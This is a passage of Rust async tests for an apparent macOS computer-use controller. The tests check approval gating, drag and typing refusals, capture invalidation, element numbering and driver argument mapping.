/// ts: a background drag that started a drag-and-drop session drops the capture and asks to check first
#[tokio::test]
async fn a_background_drag_that_started_a_drag_and_drop_session_drops_the_capture_and_asks_to_check_first() {
    let h = harness(true, 0);
    capture(&h.controller, "som").await;
    h.session.set_sync_handler(|name, args, driver| {
        if name == "drag" { drag_and_drop_session_refusal(42, 7) } else { driver.call(name, args) }
    });
    let raised = approved_result(
        &h.controller,
        "drag-dnd",
        &json!({ "action": "drag", "from_coordinate": [1, 1], "to_coordinate": [9, 9] }),
    )
    .await;
    let raised = raised.expect_err("the approved action must be refused");
    assert_eq!(raised.code(), Some("drag_released"));
    let message = raised.to_string();
    assert!(message.contains("started a macOS drag-and-drop session and was released"), "got: {message}");
    assert!(message.contains("Capture the window again"), "got: {message}");
    assert!(message.contains("only if nothing changed"), "got: {message}");
    let drags = h.session.calls_named("drag");
    assert_eq!(drags.len(), 1);
    assert_eq!(drags[0].args.get("delivery_mode"), None);
    assert_eq!(h.controller.lifecycle_state(), ControllerLifecycleState::Ready);
    assert!(!capture_still_usable(&h.controller).await);
    // A foreground retry cannot reuse the old screenshot's coordinates either.
    let err = h
        .controller
        .approval_for(
            &json!({ "action": "drag", "from_coordinate": [1, 1], "to_coordinate": [9, 9], "delivery_mode": "foreground" }),
            None,
        )
        .await
        .unwrap_err();
    assert!(err.to_string().contains("screenshot"), "got: {err}");
    h.controller.close().await;
}

/// `approved`, keeping the controller error (with its code) instead of only its message.
async fn approved_result(
    ctrl: &ComputerUseController,
    id: &str,
    args: &Value,
) -> Result<ComputerUseToolResult, aiden_computer_use::controller::ControllerError> {
    let approval = ctrl.approval_for(args, None).await?.expect("approval expected");
    ctrl.authorize(id, args, &approval)?;
    ctrl.execute(id, args, None).await
}

/// ts: a background drag refused before any input offers a foreground retry and keeps the capture
#[tokio::test]
async fn a_background_drag_refused_before_any_input_offers_a_foreground_retry_and_keeps_the_capture() {
    let h = harness(true, 0);
    capture(&h.controller, "som").await;
    // drag.rs Electron route: refused before dispatch (effect refused).
    h.session.set_sync_handler(|name, args, driver| {
        if name == "drag" {
            coded_refusal(
                "background_unavailable",
                "Background drag is unavailable for this Electron window.",
                json!({
                    "event_kind": "mouse_drag",
                    "suggestion": "Retry this action with delivery_mode:\"foreground\".",
                    "escalation": { "recommended": "foreground", "reason": "Electron windows lose the release" }
                }),
            )
        } else {
            driver.call(name, args)
        }
    });
    let raised = approved_result(
        &h.controller,
        "drag-refused",
        &json!({ "action": "drag", "from_coordinate": [1, 1], "to_coordinate": [9, 9] }),
    )
    .await;
    let raised = raised.expect_err("the approved action must be refused");
    assert_eq!(raised.code(), Some("foreground_required"));
    assert!(raised.to_string().contains("delivery_mode \"foreground\""), "got: {raised}");
    assert_eq!(h.session.calls_named("drag").len(), 1);
    assert_eq!(h.controller.lifecycle_state(), ControllerLifecycleState::Ready);
    assert!(capture_still_usable(&h.controller).await);
    h.controller.close().await;
}

/// ts: a background_unavailable refusal after input was sent is an unknown execution
#[tokio::test]
async fn a_background_unavailable_refusal_after_input_was_sent_is_an_unknown_execution() {
    let h = harness(false, 0);
    capture(&h.controller, "ax").await;
    h.session.set_sync_handler(|name, args, driver| {
        if name == "type_text" {
            coded_refusal(
                "background_unavailable",
                "Stopped after the first characters.",
                json!({ "effect": "partial" }),
            )
        } else {
            driver.call(name, args)
        }
    });
    let raised = approved_result(&h.controller, "bg-partial", &json!({ "action": "type", "text": "hello" })).await;
    let raised = raised.expect_err("the approved action must be refused");
    assert_eq!(raised.code(), Some("execution_unknown"));
    assert!(raised.to_string().contains("never repeat it blindly"), "got: {raised}");
    assert_eq!(h.controller.lifecycle_state(), ControllerLifecycleState::Ready);
    assert!(!capture_still_usable(&h.controller).await);
    h.controller.close().await;
}

/// ts: a WindowServer connection refusal is reported as setup, not a foreground retry
#[tokio::test]
async fn a_windowserver_connection_refusal_is_reported_as_setup_not_a_foreground_retry() {
    let h = harness(false, 0);
    capture(&h.controller, "ax").await;
    // tools/mod.rs: code background_unavailable with reason windowserver_connection_invalid.
    h.session.set_sync_handler(|name, args, driver| {
        if name == "type_text" { window_server_connection_refusal(42, 7) } else { driver.call(name, args) }
    });
    let raised = approved_result(&h.controller, "ws-invalid", &json!({ "action": "type", "text": "hi" })).await;
    let raised = raised.expect_err("the approved action must be refused");
    assert_eq!(raised.code(), Some("permission_required"));
    assert!(raised.to_string().contains("windowserver_connection_invalid"), "got: {raised}");
    assert!(!raised.to_string().contains("delivery_mode"), "got: {raised}");
    assert!(capture_still_usable(&h.controller).await);
    h.controller.close().await;
}

/// ts: denied focus_app leaves the prior capture target intact
#[tokio::test]
async fn denied_focus_app_leaves_the_prior_capture_target_intact() {
    let h = harness(false, 0);
    capture(&h.controller, "ax").await;
    let before = h.controller.target_revision();
    let approval =
        h.controller.approval_for(&json!({ "action": "focus_app", "app": "com.apple.Safari" }), None).await.unwrap();
    assert!(approval.is_some());
    assert_eq!(h.controller.target_revision(), before);
    // Prior AX elements remain usable after a denied (never-authorized) focus preview.
    let click_approval = h.controller.approval_for(&json!({ "action": "click", "element": 0 }), None).await.unwrap();
    assert!(click_approval.is_some());
    h.controller.close().await;
}

/// ts: does not start cua-driver for construction or local wait
#[tokio::test]
async fn does_not_start_cua_driver_for_construction_or_local_wait() {
    let h = harness(true, 0);
    assert_eq!(h.factory_count.load(Ordering::SeqCst), 0);
    h.controller.execute("wait", &json!({ "action": "wait", "seconds": 0 }), None).await.unwrap();
    assert_eq!(h.factory_count.load(Ordering::SeqCst), 0);
    h.controller.close().await;
}

/// ts: shares one lazy startup across concurrent first discovery calls
#[tokio::test]
async fn shares_one_lazy_startup_across_concurrent_first_discovery_calls() {
    let h = harness(false, 20);
    let a1 = json!({ "action": "list_apps" });
    let a2 = json!({ "action": "list_windows" });
    let (r1, r2) = tokio::join!(h.controller.execute("apps", &a1, None), h.controller.execute("windows", &a2, None));
    r1.unwrap();
    r2.unwrap();
    assert_eq!(h.factory_count.load(Ordering::SeqCst), 1);
    assert_eq!(h.host.create_count.load(Ordering::SeqCst), 1);
    h.controller.close().await;
}

fn image_data(block: &ToolContentBlock) -> Option<&str> {
    match block {
        ToolContentBlock::Image { data, .. } => Some(data.as_str()),
        ToolContentBlock::Text { .. } => None,
    }
}

fn text_of(block: &ToolContentBlock) -> &str {
    match block {
        ToolContentBlock::Text { text } => text.as_str(),
        ToolContentBlock::Image { .. } => panic!("expected a text block"),
    }
}

/// ts: maps capture modes to Pi images only for positively vision-capable models
#[tokio::test]
async fn maps_capture_modes_to_pi_images_only_for_positively_vision_capable_models() {
    let sentinel = screenshot_sentinel();
    let vision = harness(true, 0);
    let som = capture(&vision.controller, "som").await;
    assert_eq!(som.content.len(), 2);
    assert_eq!(image_data(&som.content[1]), Some(sentinel.as_str()));
    assert!(!text_of(&som.content[0]).contains(&sentinel));
    let details = format!("{:?}", som.details);
    assert!(!details.contains(&sentinel));
    assert!(!details.contains("SHOULD_NOT_LEAK"));
    assert!(!text_of(&som.content[0]).contains("SHOULD_NOT_LEAK"));
    let capture_call = vision.session.calls_named("get_window_state").remove(0);
    // 0.36 ignores the deprecated capture_mode, so Aiden never sends it.
    assert_eq!(
        Value::Object(capture_call.args),
        json!({ "pid": 42, "window_id": 7, "include_screenshot": true, "max_elements": 500, "tree_format": "elements" })
    );
    assert_eq!(som.details.element_count, Some(2));
    let pixels = capture(&vision.controller, "vision").await;
    assert_eq!(pixels.details.mode.as_deref(), Some("vision"));
    assert!(image_data(&pixels.content[1]).is_some());
    assert_eq!(
        Value::Object(vision.session.calls().last().unwrap().args.clone()),
        json!({ "pid": 42, "window_id": 7, "include_accessibility_tree": false, "include_screenshot": true, "tree_format": "markdown" })
    );
    // The screenshot-only snapshot still anchors pixel actions.
    approved(&vision.controller, "vision-click", &json!({ "action": "click", "coordinate": [10, 10] })).await.unwrap();
    vision.controller.close().await;

    let text_only = harness(false, 0);
    let degraded = capture(&text_only.controller, "vision").await;
    assert_eq!(degraded.content.len(), 1);
    assert_eq!(degraded.details.mode.as_deref(), Some("ax"));
    assert_eq!(degraded.details.degraded_to_accessibility, Some(true));
    let text_capture = text_only.session.calls_named("get_window_state").remove(0);
    assert_eq!(
        Value::Object(text_capture.args),
        json!({ "pid": 42, "window_id": 7, "include_screenshot": false, "max_elements": 500, "tree_format": "elements" })
    );
    assert!(!format!("{degraded:?}").contains(&sentinel));
    text_only.controller.close().await;
}

/// ts: som capture requests the elements tree_format and still mints tokens
#[tokio::test]
async fn som_capture_requests_the_elements_tree_format_and_still_mints_tokens() {
    let h = harness(true, 0);
    let result = capture(&h.controller, "som").await;
    let capture_call = h.session.calls_named("get_window_state").remove(0);
    assert_eq!(capture_call.args.get("tree_format").and_then(Value::as_str), Some("elements"));
    let elements = captured_elements(&result);
    assert!(!elements.is_empty());
    let labels: Vec<Option<&str>> = elements.iter().map(|e| obj_get(e, "label").and_then(Value::as_str)).collect();
    assert_eq!(labels, vec![Some("First"), Some("Second")]);
    // The numbered rows are actionable: element 1 resolves to its driver token.
    approved(&h.controller, "lean-click", &json!({ "action": "click", "element": 1 })).await.unwrap();
    let click = h.session.calls().last().unwrap().clone();
    assert_eq!(click.name, "click");
    assert_eq!(click.args.get("element_token").and_then(Value::as_str), Some(h.session.latest_token(1).as_str()));
    h.controller.close().await;
}

/// ts: capture by app filters list_windows host-side
#[tokio::test]
async fn capture_by_app_filters_list_windows_host_side() {
    let h = harness(false, 0);
    // The bundle id names no window directly: only the host-side filter's bundle match returns
    // Safari's row, and nothing else is offered.
    let result = h
        .controller
        .execute("by-bundle", &json!({ "action": "capture", "mode": "ax", "app": "com.apple.Safari" }), None)
        .await
        .unwrap();
    let listings: Vec<Value> =
        h.session.calls_named("list_windows").into_iter().map(|c| Value::Object(c.args)).collect();
    assert_eq!(listings, vec![json!({ "app": "com.apple.Safari" })]);
    let returned = h.session.results_of("list_windows").remove(0);
    let pids: Vec<Option<f64>> = obj_get(&returned, "structuredContent")
        .and_then(|s| obj_get(s, "windows"))
        .and_then(Value::as_array)
        .unwrap()
        .iter()
        .map(|w| num(obj_get(w, "pid")))
        .collect();
    assert_eq!(pids, vec![Some(42.0)]);
    assert_eq!(result.details.target.as_ref().unwrap().pid, 42);
    assert_eq!(result.details.target.as_ref().unwrap().window_id, 7);

    // A name the filter does not match finds no window, even though an unfiltered host listing has three.
    let err = h
        .controller
        .execute("no-match", &json!({ "action": "capture", "mode": "ax", "app": "Notes" }), None)
        .await
        .unwrap_err();
    assert!(err.to_string().contains("No window matched app \"Notes\""), "got: {err}");
    let listings: Vec<Value> =
        h.session.calls_named("list_windows").into_iter().map(|c| Value::Object(c.args)).collect();
    assert_eq!(listings, vec![json!({ "app": "com.apple.Safari" }), json!({ "app": "Notes" })]);
    h.controller.close().await;
}

/// ts: changes_only capture sends since and reports no_change
#[tokio::test]
async fn changes_only_capture_sends_since_and_reports_no_change() {
    let h = harness(false, 0);
    let changes_only = json!({ "action": "capture", "mode": "ax", "app": "Safari", "changes_only": true });
    let reads = || h.session.calls_named("get_window_state");
    let note = |p: &Object| p.get("note").map(|n| js_str(Some(n))).unwrap_or_default();

    // No earlier snapshot of this window: a normal full capture, said so.
    let first = payload_of(&h.controller.execute("changes-first", &changes_only, None).await.unwrap());
    assert_eq!(reads()[0].args.get("since"), None);
    assert_eq!(first.get("elements").and_then(Value::as_array).map(Vec::len), Some(2));
    assert!(note(&first).contains("no previous capture"), "note: {}", note(&first));

    // Nothing changed: the driver diffs against the first snapshot, but a changes_only read never
    // carries or keeps element numbers.
    let unchanged = payload_of(&h.controller.execute("changes-none", &changes_only, None).await.unwrap());
    assert_eq!(reads()[1].args.get("since").and_then(Value::as_str), Some(h.session.snapshot_of(0).as_str()));
    assert_eq!(unchanged.get("no_change"), Some(&Value::Bool(true)));
    assert_eq!(unchanged.get("elements"), None);
    assert!(note(&unchanged).contains("full capture"), "note: {}", note(&unchanged));
    let err = h.controller.approval_for(&json!({ "action": "click", "element": 1 }), None).await.unwrap_err();
    assert!(err.to_string().contains("latest capture"), "got: {err}");
    assert!(!h.session.calls().iter().any(|c| c.name == "click"));

    // Something changed: the diff rows come back without element numbers, and acting by number now
    // needs a full capture.
    h.session.driver.lock().unwrap().elements_fn = Arc::new(|_| {
        vec![
            json!({ "role": "AXButton", "label": "First", "frame": { "x": 110, "y": 60, "w": 20, "h": 20 }, "depth": 1 }),
            json!({ "role": "AXButton", "label": "Second", "value": "on", "frame": { "x": 250, "y": 100, "w": 20, "h": 20 }, "depth": 1 }),
            json!({ "role": "AXButton", "label": "Third", "frame": { "x": 150, "y": 60, "w": 20, "h": 20 }, "depth": 1 }),
        ]
    });
    let changed = payload_of(&h.controller.execute("changes-some", &changes_only, None).await.unwrap());
    assert_eq!(reads()[2].args.get("since").and_then(Value::as_str), Some(h.session.snapshot_of(1).as_str()));
    assert_eq!(changed.get("no_change"), None);
    assert_eq!(changed.get("elements"), None);
    assert_eq!(changed.get("diff_counts"), Some(&json!({ "added": 1, "changed": 1, "removed": 0 })));
    let changes = changed.get("changes").map(|c| js_str(Some(c))).unwrap_or_default();
    assert!(changes.lines().any(|line| line.starts_with("+ ") && line.contains("Third")), "changes: {changes}");
    assert!(note(&changed).contains("full capture"), "note: {}", note(&changed));
    let err = h.controller.approval_for(&json!({ "action": "click", "element": 1 }), None).await.unwrap_err();
    assert!(err.to_string().contains("latest capture"), "got: {err}");

    // A different element budget is a different view: the driver answers with a full read, which
    // numbers elements like any full capture.
    let fallback = payload_of(
        &h.controller
            .execute(
                "changes-view",
                &json!({ "action": "capture", "mode": "ax", "app": "Safari", "changes_only": true, "max_elements": 400 }),
                None,
            )
            .await
            .unwrap(),
    );
    assert_eq!(reads()[3].args.get("since").and_then(Value::as_str), Some(h.session.snapshot_of(2).as_str()));
    assert_eq!(fallback.get("elements").and_then(Value::as_array).map(Vec::len), Some(3));
    assert!(note(&fallback).contains("view_changed"), "note: {}", note(&fallback));
    approved(&h.controller, "after-fallback", &json!({ "action": "click", "element": 2 })).await.unwrap();
    assert_eq!(
        h.session.calls().last().unwrap().args.get("element_token").and_then(Value::as_str),
        Some(format!("{}:2", h.session.snapshot_of(3)).as_str())
    );
    h.controller.close().await;
}

/// ts: a no_change read after an unrendered row vanished never keeps the old element numbers
#[tokio::test]
async fn a_no_change_read_after_an_unrendered_row_vanished_never_keeps_the_old_element_numbers() {
    let h = harness(false, 0);
    let labelled = |payload: &Object, label: &str| -> Option<f64> {
        payload
            .get("elements")
            .and_then(Value::as_array)
            .and_then(|els| els.iter().find(|e| obj_get(e, "label").and_then(Value::as_str) == Some(label)))
            .and_then(|e| num(obj_get(e, "element_index")))
    };
    let clicks = || h.session.calls_named("click");
    h.session.driver.lock().unwrap().elements_fn = Arc::new(|_| echo_row_elements());

    let full = payload_of(&capture(&h.controller, "ax").await);
    let cancel = labelled(&full, "Cancel").expect("Cancel row");

    // The echo text row the driver never rendered disappears: the rendered rows are identical, so
    // the driver says no_change, yet every later index moved.
    h.session.driver.lock().unwrap().elements_fn = Arc::new(|_| echo_row_pruned_elements());
    let unchanged = payload_of(
        &h.controller
            .execute(
                "echo-gone",
                &json!({ "action": "capture", "mode": "ax", "app": "Safari", "changes_only": true }),
                None,
            )
            .await
            .unwrap(),
    );
    assert_eq!(unchanged.get("no_change"), Some(&Value::Bool(true)));
    assert_eq!(unchanged.get("elements"), None);
    assert!(unchanged.get("note").map(|n| js_str(Some(n))).unwrap_or_default().contains("full capture"));

    // The old Cancel number must not reach the driver, where it now names Delete.
    let err = h.controller.approval_for(&json!({ "action": "click", "element": cancel }), None).await.unwrap_err();
    assert!(err.to_string().contains("latest capture"), "got: {err}");
    assert_eq!(clicks().len(), 0);

    // A full capture renumbers the dialog: the old Cancel number is Delete now, and Cancel is
    // reachable at its new number.
    let fresh = payload_of(&capture(&h.controller, "ax").await);
    assert_eq!(labelled(&fresh, "Delete"), Some(cancel));
    let fresh_cancel = labelled(&fresh, "Cancel").expect("fresh Cancel row");
    approved(&h.controller, "cancel-after", &json!({ "action": "click", "element": fresh_cancel })).await.unwrap();
    assert_eq!(clicks().len(), 1);
    let latest = h.session.results_of("get_window_state").len() - 1;
    assert_eq!(
        clicks()[0].args.get("element_token").and_then(Value::as_str),
        Some(format!("{}:{}", h.session.snapshot_of(latest), fresh_cancel as u64).as_str())
    );
    let last_result = h.session.results.lock().unwrap().last().unwrap().1.clone();
    assert_eq!(obj_get(&last_result, "isError"), None);
    h.controller.close().await;
}

/// ts: changes_only reports the focused row on no_change and needs a baseline snapshot
#[tokio::test]
async fn changes_only_reports_the_focused_row_on_no_change_and_needs_a_baseline_snapshot() {
    let h = harness(false, 0);
    let changes_only = json!({ "action": "capture", "mode": "ax", "app": "Safari", "changes_only": true });
    h.session.driver.lock().unwrap().elements_fn = Arc::new(|_| {
        vec![
            json!({ "role": "AXButton", "label": "First", "frame": { "x": 110, "y": 60, "w": 20, "h": 20 }, "depth": 1 }),
            json!({ "role": "AXTextField", "label": "Search", "focused": true, "frame": { "x": 250, "y": 100, "w": 20, "h": 20 }, "depth": 1 }),
        ]
    });
    capture(&h.controller, "ax").await;
    let unchanged = payload_of(&h.controller.execute("focus-none", &changes_only, None).await.unwrap());
    assert_eq!(unchanged.get("no_change"), Some(&Value::Bool(true)));
    assert_eq!(unchanged.get("focused_element").and_then(Value::as_str), Some("[1] AXTextField \"Search\""));

    // A tree read that publishes no snapshot_id leaves nothing to diff against: the next
    // changes_only read is a full capture, not a diff against an older snapshot.
    h.session.set_sync_handler(|name, args, driver| {
        let mut result = driver.call(name, args);
        if name == "get_window_state"
            && let Some(sc) =
                result.as_object_mut().and_then(|o| o.get_mut("structuredContent")).and_then(Value::as_object_mut)
        {
            sc.remove("snapshot_id");
        }
        result
    });
    capture(&h.controller, "ax").await;
    *h.session.handler.lock().unwrap() = None;
    let full = payload_of(&h.controller.execute("after-no-id", &changes_only, None).await.unwrap());
    assert_eq!(h.session.calls_named("get_window_state").last().unwrap().args.get("since"), None);
    assert_eq!(full.get("elements").and_then(Value::as_array).map(Vec::len), Some(2));
    assert!(full.get("note").map(|n| js_str(Some(n))).unwrap_or_default().contains("no previous capture"));
    h.controller.close().await;
}

/// ts: capture with an open menu lists its items; a closed menu lists only titles
#[tokio::test]
async fn capture_with_an_open_menu_lists_its_items_a_closed_menu_lists_only_titles() {
    let menu_bar = || {
        vec![
            json!({ "role": "AXMenuBarItem", "label": "File", "frame": { "x": 110, "y": 52, "w": 30, "h": 16 }, "depth": 1 }),
            json!({ "role": "AXMenuBarItem", "label": "Edit", "frame": { "x": 145, "y": 52, "w": 30, "h": 16 }, "depth": 1 }),
        ]
    };
    let open_file_menu = move || {
        let bar = menu_bar();
        vec![
            bar[0].clone(),
            json!({ "role": "AXMenu", "label": "File", "frame": { "x": 110, "y": 68, "w": 120, "h": 60 }, "depth": 2 }),
            json!({ "role": "AXMenuItem", "label": "New Window", "frame": { "x": 112, "y": 70, "w": 116, "h": 18 }, "depth": 3 }),
            json!({ "role": "AXMenuItem", "label": "Close Window", "frame": { "x": 112, "y": 90, "w": 116, "h": 18 }, "depth": 3 }),
            bar[1].clone(),
        ]
    };
    let labels_and_roles = |elements: &[Value]| -> Vec<String> {
        elements.iter().map(|e| format!("{}:{}", js_str(obj_get(e, "role")), js_str(obj_get(e, "label")))).collect()
    };

    let open = harness(false, 0);
    open.session.driver.lock().unwrap().elements_fn = Arc::new(move |_| open_file_menu());
    let open_capture = captured_elements(&capture(&open.controller, "ax").await);
    assert_eq!(
        labels_and_roles(&open_capture),
        vec![
            "AXMenuBarItem:File",
            "AXMenu:File",
            "AXMenuItem:New Window",
            "AXMenuItem:Close Window",
            "AXMenuBarItem:Edit"
        ]
    );
    // An open menu's item is addressable by the number the capture reported.
    approved(&open.controller, "menu-item", &json!({ "action": "click", "element": 2 })).await.unwrap();
    assert_eq!(
        open.session.calls().last().unwrap().args.get("element_token").and_then(Value::as_str),
        Some(open.session.latest_token(2).as_str())
    );
    open.controller.close().await;

    let closed = harness(false, 0);
    closed.session.driver.lock().unwrap().elements_fn = Arc::new(move |_| menu_bar());
    let closed_capture = captured_elements(&capture(&closed.controller, "ax").await);
    assert_eq!(labels_and_roles(&closed_capture), vec!["AXMenuBarItem:File", "AXMenuBarItem:Edit"]);
    closed.controller.close().await;
}

/// ts: desktop capture resolves an actionable shell window without persistent driver config
#[tokio::test]
async fn desktop_capture_resolves_an_actionable_shell_window_without_persistent_driver_config() {
    let sentinel = screenshot_sentinel();
    let vision = harness(true, 0);
    let result = vision
        .controller
        .execute("desktop", &json!({ "action": "capture", "app": "desktop", "mode": "vision" }), None)
        .await
        .unwrap();
    assert!(image_data(&result.content[1]).is_some());
    let names: Vec<String> = vision.session.calls().into_iter().map(|c| c.name).collect();
    assert_eq!(names, vec!["list_windows", "get_window_state"]);
    let click =
        approved(&vision.controller, "click", &json!({ "action": "click", "coordinate": [1, 1] })).await.unwrap();
    assert_eq!(click.details.target.as_ref().unwrap().pid, 99);
    let driver_click = vision.session.calls().last().unwrap().clone();
    assert_eq!(driver_click.name, "click");
    assert_eq!(driver_click.args.get("target"), Some(&json!({ "kind": "window", "pid": 99, "window_id": 9 })));
    vision.controller.close().await;

    let text = harness(false, 0);
    let fallback = text
        .controller
        .execute("desktop-text", &json!({ "action": "capture", "app": "screen", "mode": "vision" }), None)
        .await
        .unwrap();
    assert_eq!(fallback.content.len(), 1);
    let last = text.session.calls().last().unwrap().clone();
    assert_eq!(last.name, "get_window_state");
    assert_eq!(last.args.get("include_screenshot"), Some(&Value::Bool(false)));
    assert!(!format!("{fallback:?}").contains(&sentinel));
    text.controller.close().await;
}

/// ts: desktop resolution ignores Finder folders and desktop-named third-party apps
#[tokio::test]
async fn desktop_resolution_ignores_finder_folders_and_desktop_named_third_party_apps() {
    let false_positive_windows = vec![
        json!({ "pid": 301, "window_id": 31, "app_name": "Finder", "title": "aiden-macos-worktrees", "z_index": 200, "is_on_screen": true, "bounds": { "x": 0, "y": 0, "width": 800, "height": 600 } }),
        json!({ "pid": 302, "window_id": 32, "app_name": "Creative Cloud Desktop", "title": "Creative Cloud Desktop", "z_index": 190, "is_on_screen": true, "bounds": { "x": 0, "y": 0, "width": 800, "height": 600 } }),
        json!({ "pid": 301, "window_id": 34, "app_name": "Finder", "title": "", "z_index": 180, "is_on_screen": false, "bounds": { "x": 0, "y": 0, "width": 64, "height": 64 } }),
        json!({ "pid": 301, "window_id": 35, "app_name": "Finder", "title": "", "z_index": 170, "is_on_screen": false, "bounds": { "x": 0, "y": 0, "width": 1800, "height": 39 } }),
    ];
    let exact = harness(true, 0);
    let mut windows = false_positive_windows.clone();
    windows.push(json!({ "pid": 303, "window_id": 33, "app_name": "Finder", "title": "Desktop", "z_index": 1, "is_on_screen": true, "bounds": { "x": 0, "y": 0, "width": 1440, "height": 900 } }));
    exact.session.driver.lock().unwrap().windows = windows;
    let captured = exact
        .controller
        .execute("desktop-exact", &json!({ "action": "capture", "app": "desktop", "mode": "vision" }), None)
        .await
        .unwrap();
    assert_eq!(captured.details.target.as_ref().unwrap().pid, 303);
    assert_eq!(captured.details.target.as_ref().unwrap().window_id, 33);
    exact.controller.close().await;

    let missing = harness(true, 0);
    missing.session.driver.lock().unwrap().windows = false_positive_windows;
    let err = missing
        .controller
        .execute("desktop-missing", &json!({ "action": "capture", "app": "screen", "mode": "vision" }), None)
        .await
        .unwrap_err();
    assert!(err.to_string().contains("No exact desktop or OS shell window"), "got: {err}");
    assert!(!missing.session.calls().iter().any(|c| c.name == "get_window_state"));
    missing.controller.close().await;
}

/// ts: maps every action to arguments the pinned 0.36.0 schemas admit
#[tokio::test]
async fn maps_every_action_to_arguments_the_pinned_0_36_0_schemas_admit() {
    let h = harness(true, 0);
    let mut tokens: Vec<String> = Vec::new();
    capture(&h.controller, "som").await;
    tokens.push(h.session.latest_token(0));
    approved(&h.controller, "a1", &json!({ "action": "click", "element": 0 })).await.unwrap();
    capture(&h.controller, "som").await;
    approved(&h.controller, "a2", &json!({ "action": "middle_click", "coordinate": [3, 4] })).await.unwrap();
    capture(&h.controller, "som").await;
    approved(&h.controller, "a3", &json!({ "action": "double_click", "coordinate": [5, 6] })).await.unwrap();
    capture(&h.controller, "som").await;
    approved(&h.controller, "a4", &json!({ "action": "click", "element": 1, "modifiers": ["cmd"] })).await.unwrap();
    capture(&h.controller, "som").await;
    approved(&h.controller, "a5", &json!({ "action": "scroll", "direction": "down", "coordinate": [7, 8] }))
        .await
        .unwrap();
    approved(&h.controller, "a6", &json!({ "action": "type", "text": "hello" })).await.unwrap();
    approved(&h.controller, "a7", &json!({ "action": "key", "keys": "cmd+s" })).await.unwrap();
    approved(&h.controller, "a8", &json!({ "action": "key", "keys": "return" })).await.unwrap();
    capture(&h.controller, "som").await;
    tokens.push(h.session.latest_token(1));
    approved(&h.controller, "a9", &json!({ "action": "set_value", "element": 1, "value": "Blue" })).await.unwrap();

    let calls: Vec<RecordedCall> = h
        .session
        .calls()
        .into_iter()
        .filter(|c| !c.name.starts_with("list_") && c.name != "get_window_state")
        .collect();
    let target = json!({ "kind": "window", "pid": 42, "window_id": 7 });
    let modified_token = calls[3].args.get("element_token").cloned().unwrap_or(Value::Null);
    let actual: Vec<Value> = calls.iter().map(|c| json!([c.name.as_str(), Value::Object(c.args.clone())])).collect();
    assert_eq!(
        actual,
        vec![
            json!(["click", { "target": target.clone(), "element_token": tokens[0].as_str(), "button": "left" }]),
            json!(["click", { "target": target.clone(), "x": 3, "y": 4, "button": "middle" }]),
            json!(["double_click", { "pid": 42, "window_id": 7, "x": 5, "y": 6 }]),
            json!(["click", {
                "target": target.clone(),
                "element_token": modified_token,
                "button": "left",
                "modifier": ["cmd"],
                "delivery_mode": "foreground"
            }]),
            json!(["scroll", { "target": target.clone(), "direction": "down", "amount": 3, "x": 7, "y": 8 }]),
            json!(["type_text", { "target": target.clone(), "text": "hello" }]),
            json!(["hotkey", { "target": target.clone(), "keys": ["cmd", "s"] }]),
            json!(["press_key", { "target": target.clone(), "key": "return" }]),
            json!(["set_value", { "pid": 42, "window_id": 7, "element_token": tokens[1].as_str(), "value": "Blue" }]),
        ]
    );
    // Every call reached the driver and came back as a closed ActionResult: the pinned closed
    // schemas admit each one (the TS fixture refuses anything else with `isError`).
    for call in &calls {
        assert_eq!(pinned_schema_refusal(&call.name, &call.args), None, "{}", call.name);
    }
    let results = h.session.results.lock().unwrap().clone();
    for (name, result) in results.iter().filter(|(name, _)| calls.iter().any(|c| &c.name == name)) {
        assert_eq!(result.as_object().unwrap().get("isError"), None, "{name}");
    }
    for call in &calls {
        assert_eq!(call.args.get("session"), None);
    }
    h.controller.close().await;
}

/// The TS fixture's dispatch-boundary check (`argumentRefusal` plus the modifier admission in
/// `FakeSnapshotStore.admit`): unknown arguments of a closed schema, missing required arguments,
/// a malformed `target`, or an element token outside the pinned pattern are refused.
fn pinned_schema_refusal(name: &str, args: &Object) -> Option<String> {
    let catalog = pinned_tool_catalog();
    let Some(tool) = catalog.get(name) else { return Some(format!("unknown_tool {name}")) };
    let schema = tool.input_schema.as_ref().and_then(Value::as_object).cloned().unwrap_or_default();
    let props = schema.get("properties").and_then(Value::as_object).cloned().unwrap_or_default();
    if schema.get("additionalProperties") == Some(&Value::Bool(false)) {
        if let Some(unknown) = args.keys().find(|k| !props.contains_key(k.as_str())) {
            return Some(format!("{name}: unknown argument {unknown}"));
        }
    }
    for required in schema.get("required").and_then(Value::as_array).cloned().unwrap_or_default() {
        if let Some(key) = required.as_str() {
            if !args.contains_key(key) {
                return Some(format!("{name}: missing required {key}"));
            }
        }
    }
    if let Some(target) = args.get("target") {
        if args.contains_key("pid") || args.contains_key("window_id") || args.contains_key("scope") {
            return Some("invalid_action_target: combined with legacy fields".to_owned());
        }
        let t = target.as_object().cloned().unwrap_or_default();
        let int = |v: Option<&Value>| v.and_then(Value::as_f64).is_some_and(|n| n.fract() == 0.0);
        if t.get("kind").and_then(Value::as_str) != Some("window")
            || !int(t.get("pid"))
            || !int(t.get("window_id"))
            || t.len() != 3
        {
            return Some("invalid_action_target: window target shape".to_owned());
        }
    }
    if let Some(token) = args.get("element_token") {
        let ok = token.as_str().is_some_and(|s| regex::Regex::new("^s[0-9a-f]{8}:[0-9]+$").unwrap().is_match(s));
        if !ok {
            return Some(format!("{name}: element_token does not match the schema"));
        }
    }
    if name == "click" && args.get("modifier").and_then(Value::as_array).is_some_and(|m| !m.is_empty()) {
        let window_id = args
            .get("target")
            .and_then(Value::as_object)
            .and_then(|t| t.get("window_id"))
            .or_else(|| args.get("window_id"));
        if args.get("delivery_mode").and_then(Value::as_str) != Some("foreground") || window_id.is_none() {
            return Some("click modifiers require delivery_mode:\"foreground\" and window_id".to_owned());
        }
    }
    None
}

/// The TS fixture's `codedRefusal`: `{ code, effect: "refused", ...extra }` with `isError`.
fn ts_coded_refusal(code: &str, message: &str, extra: Value) -> Value {
    let mut sc = Object::new();
    sc.insert("code", Value::from(code));
    sc.insert("effect", Value::from("refused"));
    for (k, v) in extra.as_object().cloned().unwrap_or_default() {
        sc.insert(k.as_str(), v);
    }
    json!({ "isError": true, "content": [{ "type": "text", "text": message }], "structuredContent": Value::Object(sc) })
}

fn text_payload(res: &ComputerUseToolResult) -> Object {
    res.payload_json().and_then(|v| v.as_object().cloned()).expect("JSON text payload")
}

/// ts: uses explicit foreground activation and keeps it inside the approved action
#[tokio::test]
async fn uses_explicit_foreground_activation_and_keeps_it_inside_the_approved_action() {
    let h = harness(false, 0);
    capture(&h.controller, "ax").await;
    approved(
        &h.controller,
        "fg",
        &json!({ "action": "click", "element": 0, "delivery_mode": "foreground", "bring_to_front": true }),
    )
    .await
    .unwrap();
    let calls = h.session.calls();
